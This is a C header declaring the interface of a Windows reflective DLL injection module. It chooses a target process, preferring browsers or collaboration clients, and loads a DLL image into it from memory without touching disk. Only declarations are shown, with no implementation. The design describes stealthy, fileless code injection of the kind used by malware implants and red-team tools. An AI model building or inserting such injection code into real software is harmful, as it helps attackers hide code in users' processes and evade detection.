#ifndef INJECTION_H
#define INJECTION_H

#include <stdbool.h>
#include <stddef.h>
#include <windows.h>

/** Injection module status codes. */
typedef enum injection_status_e {
    INJECTION_OK = 0,
    INJECTION_ERR_PARAM = -1,
    INJECTION_ERR_PROCESS = -2,
    INJECTION_ERR_MEMORY = -3,
    INJECTION_ERR_THREAD = -4
} injection_status_e;

/**
 * @brief Select a target process for reflective injection.
 *
 * Enumerates running processes and returns the id of a suitable target: a
 * network-facing process (browser, collaboration client) when available,
 * otherwise any non-critical process we can open. Critical system processes
 * are never targeted.
 *
 * @return A process id, or 0 when no suitable target was found.
 */
DWORD injection_target_select(void);

/**
 * @brief Reflectively inject an in-memory DLL image into a process.
 *
 * Maps the DLL into the target without touching the disk: a position
 * independent stub resolves the image's imports and relocations inside the
 * target, then calls DllMain. The DLL image is never written to disk.
 *
 * @param[in] pid      Target process id (> 0).
 * @param[in] dll      In-memory DLL image (non-NULL).
 * @param[in] dll_size Size of @p dll in bytes (> 0).
 *
 * @return INJECTION_OK on success, otherwise an error code.
 */
injection_status_e injection_reflective(DWORD pid, const BYTE *dll, size_t dll_size);

#endif /* INJECTION_H */
